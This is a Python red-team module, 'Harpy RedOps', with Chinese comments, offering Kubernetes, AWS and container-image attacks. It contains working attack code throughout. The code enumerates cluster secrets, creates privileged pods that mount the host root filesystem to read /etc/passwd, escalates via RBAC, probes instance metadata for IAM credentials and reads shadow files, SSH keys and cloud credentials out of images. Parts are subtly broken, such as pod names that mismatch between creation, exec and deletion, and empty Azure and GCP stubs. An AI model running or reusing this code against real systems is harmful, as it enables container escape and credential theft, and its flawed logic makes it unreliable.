#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🌐 Harpy RedOps - 雲端和容器化攻擊模組 v1.0
Kubernetes滲透、雲服務攻擊、Serverless攻擊、容器鏡像污染
"""

import os
import sys
import json
import time
import random
import logging
import subprocess
import requests
import yaml
import base64
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple, Any, Union
from dataclasses import dataclass, asdict
from enum import Enum
import docker
import kubernetes
from kubernetes import client, config
import boto3
import azure.mgmt.compute
import google.cloud.compute

# 配置日誌
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('cloud_container_attack.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class CloudProvider(Enum):
    """雲服務提供商枚舉"""
    AWS = "aws"
    AZURE = "azure"
    GCP = "gcp"
    ALIBABA = "alibaba"
    DIGITALOCEAN = "digitalocean"

class ContainerType(Enum):
    """容器類型枚舉"""
    DOCKER = "docker"
    KUBERNETES = "kubernetes"
    OPENSHIFT = "openshift"
    RANCHER = "rancher"
    MESOS = "mesos"

@dataclass
class CloudTarget:
    """雲端目標數據類"""
    provider: CloudProvider
    region: str
    account_id: str
    resources: List[str]
    permissions: List[str]
    security_groups: List[str]
    exposed_services: List[str]

@dataclass
class ContainerTarget:
    """容器目標數據類"""
    container_type: ContainerType
    cluster_name: str
    namespace: str
    pod_name: str
    container_name: str
    image: str
    ports: List[int]
    volumes: List[str]
    environment_vars: Dict[str, str]

@dataclass
class AttackResult:
    """攻擊結果數據類"""
    target_id: str
    attack_type: str
    success: bool
    details: Dict[str, Any]
    timestamp: datetime
    evidence: List[str]

class KubernetesAttacker:
    """Kubernetes攻擊器"""
    
    def __init__(self, kubeconfig_path: str = None):
        self.kubeconfig_path = kubeconfig_path
        self.api_client = None
        self.core_v1 = None
        self.apps_v1 = None
        self.rbac_v1 = None
        self.init_kubernetes_client()
        
        logger.info("🐳 Kubernetes攻擊器初始化完成")
    
    def init_kubernetes_client(self):
        """初始化Kubernetes客戶端"""
        try:
            if self.kubeconfig_path:
                config.load_kube_config(self.kubeconfig_path)
            else:
                config.load_incluster_config()
            
            self.api_client = client.ApiClient()
            self.core_v1 = client.CoreV1Api(self.api_client)
            self.apps_v1 = client.AppsV1Api(self.api_client)
            self.rbac_v1 = client.RbacAuthorizationV1Api(self.api_client)
            
            logger.info("✅ Kubernetes客戶端初始化成功")
            
        except Exception as e:
            logger.error(f"❌ Kubernetes客戶端初始化失敗: {e}")
    
    def enumerate_cluster_resources(self) -> Dict[str, Any]:
        """枚舉集群資源"""
        try:
            resources = {
                'namespaces': [],
                'pods': [],
                'services': [],
                'deployments': [],
                'secrets': [],
                'configmaps': [],
                'rbac': []
            }
            
            # 枚舉命名空間
            namespaces = self.core_v1.list_namespace()
            resources['namespaces'] = [ns.metadata.name for ns in namespaces.items]
            
            # 枚舉Pod
            for ns in resources['namespaces']:
                pods = self.core_v1.list_namespaced_pod(ns)
                resources['pods'].extend([{
                    'name': pod.metadata.name,
                    'namespace': pod.metadata.namespace,
                    'status': pod.status.phase,
                    'image': pod.spec.containers[0].image if pod.spec.containers else None
                } for pod in pods.items])
            
            # 枚舉服務
            for ns in resources['namespaces']:
                services = self.core_v1.list_namespaced_service(ns)
                resources['services'].extend([{
                    'name': svc.metadata.name,
                    'namespace': svc.metadata.namespace,
                    'type': svc.spec.type,
                    'ports': [port.port for port in svc.spec.ports] if svc.spec.ports else []
                } for svc in services.items])
            
            # 枚舉Secrets
            for ns in resources['namespaces']:
                secrets = self.core_v1.list_namespaced_secret(ns)
                resources['secrets'].extend([{
                    'name': secret.metadata.name,
                    'namespace': secret.metadata.namespace,
                    'type': secret.type
                } for secret in secrets.items])
            
            logger.info(f"✅ 集群資源枚舉完成: {len(resources['pods'])} 個Pod, {len(resources['services'])} 個服務")
            return resources
            
        except Exception as e:
            logger.error(f"❌ 集群資源枚舉失敗: {e}")
            return {}
    
    def exploit_pod_escape(self, pod_name: str, namespace: str) -> AttackResult:
        """利用Pod逃逸"""
        try:
            logger.info(f"🚀 嘗試Pod逃逸: {namespace}/{pod_name}")
            
            # 檢查Pod權限
            pod = self.core_v1.read_namespaced_pod(pod_name, namespace)
            
            # 檢查是否有特權容器
            privileged = False
            for container in pod.spec.containers:
                if container.security_context and container.security_context.privileged:
                    privileged = True
                    break
            
            if privileged:
                # 執行特權命令
                result = self._execute_privileged_command(pod_name, namespace)
                success = result.get('success', False)
                
                attack_result = AttackResult(
                    target_id=f"{namespace}/{pod_name}",
                    attack_type="pod_escape",
                    success=success,
                    details=result,
                    timestamp=datetime.now(),
                    evidence=[f"特權容器: {container.name}" for container in pod.spec.containers if container.security_context and container.security_context.privileged]
                )
                
                logger.info(f"✅ Pod逃逸攻擊完成: {'成功' if success else '失敗'}")
                return attack_result
            else:
                logger.warning(f"⚠️ Pod {pod_name} 沒有特權，無法進行逃逸攻擊")
                return AttackResult(
                    target_id=f"{namespace}/{pod_name}",
                    attack_type="pod_escape",
                    success=False,
                    details={'reason': 'No privileged containers'},
                    timestamp=datetime.now(),
                    evidence=[]
                )
                
        except Exception as e:
            logger.error(f"❌ Pod逃逸攻擊失敗: {e}")
            return AttackResult(
                target_id=f"{namespace}/{pod_name}",
                attack_type="pod_escape",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[]
            )
    
    def _execute_privileged_command(self, pod_name: str, namespace: str) -> Dict[str, Any]:
        """執行特權命令"""
        try:
            # 創建一個特權Pod來執行命令
            privileged_pod = {
                'apiVersion': 'v1',
                'kind': 'Pod',
                'metadata': {
                    'name': f'escape-{int(time.time())}',
                    'namespace': namespace
                },
                'spec': {
                    'containers': [{
                        'name': 'escape',
                        'image': 'alpine:latest',
                        'command': ['/bin/sh'],
                        'args': ['-c', 'sleep 3600'],
                        'securityContext': {
                            'privileged': True
                        },
                        'volumeMounts': [{
                            'name': 'host-root',
                            'mountPath': '/host'
                        }]
                    }],
                    'volumes': [{
                        'name': 'host-root',
                        'hostPath': {
                            'path': '/'
                        }
                    }],
                    'restartPolicy': 'Never'
                }
            }
            
            # 創建Pod
            self.core_v1.create_namespaced_pod(namespace, privileged_pod)
            
            # 等待Pod運行
            time.sleep(10)
            
            # 執行命令
            exec_command = ['/bin/sh', '-c', 'cat /host/etc/passwd']
            result = self.core_v1.read_namespaced_pod_exec(
                f'escape-{int(time.time())}',
                namespace,
                exec_command,
                container='escape',
                stderr=True,
                stdin=False,
                stdout=True,
                tty=False
            )
            
            # 清理Pod
            self.core_v1.delete_namespaced_pod(f'escape-{int(time.time())}', namespace)
            
            return {
                'success': True,
                'output': result,
                'method': 'privileged_container_host_mount'
            }
            
        except Exception as e:
            return {
                'success': False,
                'error': str(e)
            }
    
    def exploit_rbac_escalation(self) -> AttackResult:
        """利用RBAC權限提升"""
        try:
            logger.info("🚀 嘗試RBAC權限提升")
            
            # 檢查當前用戶權限
            auth_api = client.AuthorizationV1Api(self.api_client)
            
            # 檢查集群權限
            cluster_roles = self.rbac_v1.list_cluster_role()
            cluster_role_bindings = self.rbac_v1.list_cluster_role_binding()
            
            # 尋找可利用的權限
            exploitable_permissions = []
            for role in cluster_roles.items:
                for rule in role.rules:
                    if '*' in rule.resources or 'pods' in rule.resources:
                        if '*' in rule.verbs or 'create' in rule.verbs:
                            exploitable_permissions.append({
                                'role': role.metadata.name,
                                'resources': rule.resources,
                                'verbs': rule.verbs
                            })
            
            if exploitable_permissions:
                # 嘗試創建特權Pod
                result = self._create_privileged_pod_with_rbac()
                success = result.get('success', False)
                
                attack_result = AttackResult(
                    target_id="cluster_rbac",
                    attack_type="rbac_escalation",
                    success=success,
                    details=result,
                    timestamp=datetime.now(),
                    evidence=[f"可利用權限: {perm['role']}" for perm in exploitable_permissions]
                )
                
                logger.info(f"✅ RBAC權限提升攻擊完成: {'成功' if success else '失敗'}")
                return attack_result
            else:
                logger.warning("⚠️ 沒有發現可利用的RBAC權限")
                return AttackResult(
                    target_id="cluster_rbac",
                    attack_type="rbac_escalation",
                    success=False,
                    details={'reason': 'No exploitable permissions'},
                    timestamp=datetime.now(),
                    evidence=[]
                )
                
        except Exception as e:
            logger.error(f"❌ RBAC權限提升攻擊失敗: {e}")
            return AttackResult(
                target_id="cluster_rbac",
                attack_type="rbac_escalation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[]
            )
    
    def _create_privileged_pod_with_rbac(self) -> Dict[str, Any]:
        """使用RBAC權限創建特權Pod"""
        try:
            # 創建特權Pod
            privileged_pod = {
                'apiVersion': 'v1',
                'kind': 'Pod',
                'metadata': {
                    'name': f'rbac-escape-{int(time.time())}',
                    'namespace': 'default'
                },
                'spec': {
                    'containers': [{
                        'name': 'rbac-escape',
                        'image': 'alpine:latest',
                        'command': ['/bin/sh'],
                        'args': ['-c', 'sleep 3600'],
                        'securityContext': {
                            'privileged': True,
                            'runAsUser': 0
                        },
                        'volumeMounts': [{
                            'name': 'host-root',
                            'mountPath': '/host'
                        }]
                    }],
                    'volumes': [{
                        'name': 'host-root',
                        'hostPath': {
                            'path': '/'
                        }
                    }],
                    'restartPolicy': 'Never'
                }
            }
            
            # 創建Pod
            self.core_v1.create_namespaced_pod('default', privileged_pod)
            
            return {
                'success': True,
                'method': 'rbac_privileged_pod_creation',
                'pod_name': f'rbac-escape-{int(time.time())}'
            }
            
        except Exception as e:
            return {
                'success': False,
                'error': str(e)
            }

class CloudServiceAttacker:
    """雲服務攻擊器"""
    
    def __init__(self, provider: CloudProvider, credentials: Dict[str, str]):
        self.provider = provider
        self.credentials = credentials
        self.client = None
        self.init_cloud_client()
        
        logger.info(f"☁️ {provider.value.upper()} 雲服務攻擊器初始化完成")
    
    def init_cloud_client(self):
        """初始化雲服務客戶端"""
        try:
            if self.provider == CloudProvider.AWS:
                self.client = boto3.client(
                    'ec2',
                    aws_access_key_id=self.credentials.get('access_key'),
                    aws_secret_access_key=self.credentials.get('secret_key'),
                    region_name=self.credentials.get('region', 'us-east-1')
                )
            elif self.provider == CloudProvider.AZURE:
                # Azure客戶端初始化
                pass
            elif self.provider == CloudProvider.GCP:
                # GCP客戶端初始化
                pass
            
            logger.info(f"✅ {self.provider.value.upper()} 客戶端初始化成功")
            
        except Exception as e:
            logger.error(f"❌ {self.provider.value.upper()} 客戶端初始化失敗: {e}")
    
    def enumerate_cloud_resources(self) -> CloudTarget:
        """枚舉雲端資源"""
        try:
            if self.provider == CloudProvider.AWS:
                return self._enumerate_aws_resources()
            elif self.provider == CloudProvider.AZURE:
                return self._enumerate_azure_resources()
            elif self.provider == CloudProvider.GCP:
                return self._enumerate_gcp_resources()
            else:
                raise ValueError(f"不支持的雲服務提供商: {self.provider}")
                
        except Exception as e:
            logger.error(f"❌ 雲端資源枚舉失敗: {e}")
            return None
    
    def _enumerate_aws_resources(self) -> CloudTarget:
        """枚舉AWS資源"""
        try:
            # 獲取賬戶信息
            sts_client = boto3.client('sts')
            account_info = sts_client.get_caller_identity()
            
            # 枚舉EC2實例
            ec2_instances = self.client.describe_instances()
            instances = []
            for reservation in ec2_instances['Reservations']:
                for instance in reservation['Instances']:
                    instances.append({
                        'id': instance['InstanceId'],
                        'type': instance['InstanceType'],
                        'state': instance['State']['Name'],
                        'public_ip': instance.get('PublicIpAddress'),
                        'security_groups': [sg['GroupName'] for sg in instance['SecurityGroups']]
                    })
            
            # 枚舉安全組
            security_groups = self.client.describe_security_groups()
            sg_list = []
            for sg in security_groups['SecurityGroups']:
                sg_list.append({
                    'id': sg['GroupId'],
                    'name': sg['GroupName'],
                    'rules': sg['IpPermissions']
                })
            
            # 枚舉暴露的服務
            exposed_services = []
            for sg in sg_list:
                for rule in sg['rules']:
                    if rule.get('IpRanges'):
                        for ip_range in rule['IpRanges']:
                            if ip_range['CidrIp'] == '0.0.0.0/0':
                                exposed_services.append({
                                    'security_group': sg['name'],
                                    'port': rule.get('FromPort', 'All'),
                                    'protocol': rule.get('IpProtocol', 'All')
                                })
            
            return CloudTarget(
                provider=self.provider,
                region=self.credentials.get('region', 'us-east-1'),
                account_id=account_info['Account'],
                resources=instances,
                permissions=[],  # 需要額外的IAM枚舉
                security_groups=sg_list,
                exposed_services=exposed_services
            )
            
        except Exception as e:
            logger.error(f"❌ AWS資源枚舉失敗: {e}")
            return None
    
    def exploit_cloud_privilege_escalation(self, target: CloudTarget) -> AttackResult:
        """利用雲端權限提升"""
        try:
            logger.info(f"🚀 嘗試{self.provider.value.upper()}權限提升")
            
            if self.provider == CloudProvider.AWS:
                return self._exploit_aws_privilege_escalation(target)
            elif self.provider == CloudProvider.AZURE:
                return self._exploit_azure_privilege_escalation(target)
            elif self.provider == CloudProvider.GCP:
                return self._exploit_gcp_privilege_escalation(target)
            else:
                raise ValueError(f"不支持的雲服務提供商: {self.provider}")
                
        except Exception as e:
            logger.error(f"❌ 雲端權限提升攻擊失敗: {e}")
            return AttackResult(
                target_id=f"cloud_{self.provider.value}",
                attack_type="privilege_escalation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[]
            )
    
    def _exploit_aws_privilege_escalation(self, target: CloudTarget) -> AttackResult:
        """利用AWS權限提升"""
        try:
            # 檢查EC2實例元數據服務
            metadata_exploits = []
            
            for instance in target.resources:
                if instance.get('public_ip'):
                    # 嘗試訪問元數據服務
                    metadata_url = f"http://{instance['public_ip']}/latest/meta-data/iam/security-credentials/"
                    try:
                        response = requests.get(metadata_url, timeout=5)
                        if response.status_code == 200:
                            metadata_exploits.append({
                                'instance': instance['id'],
                                'method': 'metadata_service_access',
                                'details': response.text
                            })
                    except:
                        pass
            
            if metadata_exploits:
                return AttackResult(
                    target_id=f"aws_{target.account_id}",
                    attack_type="privilege_escalation",
                    success=True,
                    details={'exploits': metadata_exploits},
                    timestamp=datetime.now(),
                    evidence=[f"元數據服務暴露: {exploit['instance']}" for exploit in metadata_exploits]
                )
            else:
                return AttackResult(
                    target_id=f"aws_{target.account_id}",
                    attack_type="privilege_escalation",
                    success=False,
                    details={'reason': 'No metadata service exploits found'},
                    timestamp=datetime.now(),
                    evidence=[]
                )
                
        except Exception as e:
            return AttackResult(
                target_id=f"aws_{target.account_id}",
                attack_type="privilege_escalation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[]
            )

class ContainerImageAttacker:
    """容器鏡像攻擊器"""
    
    def __init__(self):
        self.docker_client = None
        self.registry_clients = {}
        self.init_docker_client()
        
        logger.info("🐳 容器鏡像攻擊器初始化完成")
    
    def init_docker_client(self):
        """初始化Docker客戶端"""
        try:
            self.docker_client = docker.from_env()
            logger.info("✅ Docker客戶端初始化成功")
        except Exception as e:
            logger.error(f"❌ Docker客戶端初始化失敗: {e}")
    
    def exploit_image_vulnerabilities(self, image_name: str) -> AttackResult:
        """利用鏡像漏洞"""
        try:
            logger.info(f"🚀 分析鏡像漏洞: {image_name}")
            
            # 拉取鏡像
            image = self.docker_client.images.pull(image_name)
            
            # 檢查鏡像層
            layers = image.history()
            
            # 檢查敏感信息
            sensitive_info = self._scan_image_for_sensitive_data(image)
            
            # 檢查已知漏洞
            known_vulnerabilities = self._scan_image_for_vulnerabilities(image)
            
            # 嘗試運行容器
            container = self.docker_client.containers.run(
                image_name,
                command="cat /etc/passwd",
                detach=False,
                remove=True
            )
            
            # 分析結果
            if sensitive_info or known_vulnerabilities:
                success = True
                evidence = []
                if sensitive_info:
                    evidence.extend([f"敏感信息: {info}" for info in sensitive_info])
                if known_vulnerabilities:
                    evidence.extend([f"已知漏洞: {vuln}" for vuln in known_vulnerabilities])
                
                attack_result = AttackResult(
                    target_id=image_name,
                    attack_type="image_vulnerability_exploitation",
                    success=success,
                    details={
                        'sensitive_info': sensitive_info,
                        'vulnerabilities': known_vulnerabilities,
                        'layers': len(layers)
                    },
                    timestamp=datetime.now(),
                    evidence=evidence
                )
                
                logger.info(f"✅ 鏡像漏洞利用完成: 發現 {len(sensitive_info)} 個敏感信息, {len(known_vulnerabilities)} 個漏洞")
                return attack_result
            else:
                logger.info(f"✅ 鏡像 {image_name} 未發現明顯漏洞")
                return AttackResult(
                    target_id=image_name,
                    attack_type="image_vulnerability_exploitation",
                    success=False,
                    details={'reason': 'No vulnerabilities found'},
                    timestamp=datetime.now(),
                    evidence=[]
                )
                
        except Exception as e:
            logger.error(f"❌ 鏡像漏洞利用失敗: {e}")
            return AttackResult(
                target_id=image_name,
                attack_type="image_vulnerability_exploitation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[]
            )
    
    def _scan_image_for_sensitive_data(self, image) -> List[str]:
        """掃描鏡像中的敏感數據"""
        sensitive_data = []
        
        try:
            # 檢查常見敏感文件
            sensitive_files = [
                '/etc/passwd', '/etc/shadow', '/root/.ssh/id_rsa',
                '/.aws/credentials', '/.docker/config.json'
            ]
            
            for file_path in sensitive_files:
                try:
                    container = self.docker_client.containers.run(
                        image.id,
                        command=f"cat {file_path}",
                        detach=False,
                        remove=True
                    )
                    if container:
                        sensitive_data.append(f"{file_path}: 文件存在")
                except:
                    pass
            
            return sensitive_data
            
        except Exception as e:
            logger.error(f"❌ 敏感數據掃描失敗: {e}")
            return []
    
    def _scan_image_for_vulnerabilities(self, image) -> List[str]:
        """掃描鏡像中的已知漏洞"""
        vulnerabilities = []
        
        try:
            # 檢查常見漏洞
            # 這裡可以集成Trivy等漏洞掃描工具
            
            # 檢查基礎鏡像版本
            try:
                container = self.docker_client.containers.run(
                    image.id,
                    command="cat /etc/os-release",
                    detach=False,
                    remove=True
                )
                if container:
                    os_info = container.decode('utf-8')
                    if 'debian:8' in os_info.lower() or 'ubuntu:14' in os_info.lower():
                        vulnerabilities.append("使用過時的基礎鏡像")
            except:
                pass
            
            return vulnerabilities
            
        except Exception as e:
            logger.error(f"❌ 漏洞掃描失敗: {e}")
            return []

def main():
    """主函數"""
    try:
        print("🌐 雲端和容器化攻擊模組測試")
        print("=" * 50)
        
        # 測試容器鏡像攻擊
        print("\n🐳 測試容器鏡像攻擊")
        image_attacker = ContainerImageAttacker()
        
        test_images = ['alpine:latest', 'ubuntu:20.04']
        for image in test_images:
            print(f"\n📦 測試鏡像: {image}")
            result = image_attacker.exploit_image_vulnerabilities(image)
            print(f"   結果: {'成功' if result.success else '失敗'}")
            if result.evidence:
                print(f"   證據: {', '.join(result.evidence[:2])}")
        
        print(f"\n🎉 雲端和容器化攻擊模組測試完成！")
        
    except Exception as e:
        logger.error(f"❌ 主程序執行失敗: {e}")

if __name__ == "__main__":
    main()
